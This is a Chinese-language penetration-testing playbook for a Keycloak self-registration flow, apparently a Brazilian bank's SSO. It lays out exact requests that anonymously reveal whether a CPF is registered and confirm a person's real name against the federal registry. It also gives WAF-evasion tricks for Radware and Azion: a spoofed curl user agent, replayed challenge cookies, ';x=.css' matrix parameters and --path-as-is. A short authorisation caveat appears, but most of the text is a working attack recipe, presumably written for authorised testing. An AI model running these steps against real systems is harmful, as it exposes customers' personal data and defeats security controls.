# Keycloak 自注册流程：匿名 CPF 存在性 oracle + 姓名字段逐字段真值 oracle

## 适用面
Keycloak（本例 RH-SSO/Keycloak 7.3.3.ga）开启了匿名自注册，
且 step-2 资料页会调用外部权威库（如巴西 Receita Federal）做 (CPF, fullName, 出生日期) 校验。

## 前置
1) 拿到 realm 与一个公开 client_id：从任意 SPA 的 OIDC 跳转 URL / 前端 bundle 提取
   （形如 /auth/realms/<realm>/protocol/openid-connect/auth?client_id=<cid>&...）。
2) 过前置 WAF（本例 Radware + Azion）：
   - UA 用 `curl/7.81.0`（或先 GET / 跟随 302 到 validate.perfdrive.com 拿
     __uzma/__uzmb/__uzmc/__uzmd + security=true cookie 回放）；
   - 路径段插入 matrix 参数：`/auth/realms/<realm>;x=.css/login-actions/registration;x=.css?...`
   - curl 加 `--path-as-is`（否则 ;x=.css 被归一化掉）。
3) PKCE：code_challenge=S256(...)，redirect_uri 用该 client 注册的合法回调之一，
   带上 state；client 若强制 PKCE 则必须补齐。

## 步骤
    # 0) 拿授权页 → 找「Cadastre-se」链接
    GET /auth/realms/<realm>;x=.css/protocol/openid-connect/auth?client_id=<cid>
        &redirect_uri=<合法回调>&response_type=code&scope=openid&state=<s>
        &code_challenge=<S256>&code_challenge_method=S256
    # 页面里 Cadastre-se 指向 /login-actions/registration?client_id=<cid>&tab_id=<tab>

    # 1) GET 注册页，取 csrf_token 与表单 action
    # 2) step-1：单请求 CPF 存在性 oracle
    POST /auth/realms/<realm>;x=.css/login-actions/registration;x=.css?client_id=<cid>&tab_id=<tab>
    username=<CPF>&csrf_token=<csrf>
    # 已注册 → 正文「Seu CPF já está cadastrado. Volte para a tela inicial e faça o login...」
    # 未注册 → 进入「Cadastramento de Usuário — Etapa 1 de ...」资料页

    # 3) step-2：姓名逐字段 oracle
    POST 同一 URL
    user.attributes.cpf=<CPF>&username=<CPF>&fullName=<待验证姓名>
    &user.attributes.dataNascimento=<dd/mm/yyyy>&email=<新邮箱>&password=<新口令>
    &csrf_token=<csrf>&execution=<id>

## 判据（关键：各字段错误可独立消除）
| 回显 | 含义 |
|---|---|
| 「Nome divergente do Cadastro de Pessoa Física...」 | 姓名字段被独立校验 → 换候选姓名重试，错误消失即命中真名 |
| 「Data de nascimento divergente...」 | 出生日期错误（独立字段） |
| 「O CPF informado não é válido!」 | CPF 本身 mod-11 失败（**门禁在最前**，此时其它错误不可信） |
| 进入内页 / 成功 | 三元组全部正确 |

对同一 CPF 提交假名 → 出现 Nome divergente；改成公开资料中的真实姓名 → 该条错误消失、
只剩生日错误 ⇒ 姓名字段是真值 oracle，可匿名验证指定 CPF 对应的自然人姓名。

## 影响
- 匿名单请求判定「某 CPF 是否为该行 SSO 用户」（无验证码、无频率约束）→ 可批量判定某人是否为客户。
- 结合公开文档中的真实 CPF，可匿名验证姓名（PII oracle）。
- 因真实出生日期不可得，通常无法凭空凑齐三元组完成注册、拿不到会话；
  不要把「未拿到账号」当成漏洞不成立。

## 合规红线
- 只在授权范围内做最小验证（1–2 个样本 + 对照）；不要批量枚举他人 CPF/姓名。
- 正文/报告里 CPF、姓名、邮箱一律脱敏。

## 失败/假阴性常见原因
1. 未回放 Radware __uzm* cookie 或 UA 非 curl/7.81 → 挑战页/重置，非 Keycloak 响应。
2. 忘记 matrix 参数或 --path-as-is → WAF 拦截页。
3. csrf_token/execution 过期（每次 GET 页面重新取）、tab_id 失效。
4. email 与已有账号冲突 → 报邮箱错误，掩盖 CPF/姓名字段结论；每次用不同邮箱。
5. CPF mod-11 不合法 → 只剩「não é válido」，看起来像字段校验失败。
6. 走代理 → Azion 在握手期阻断。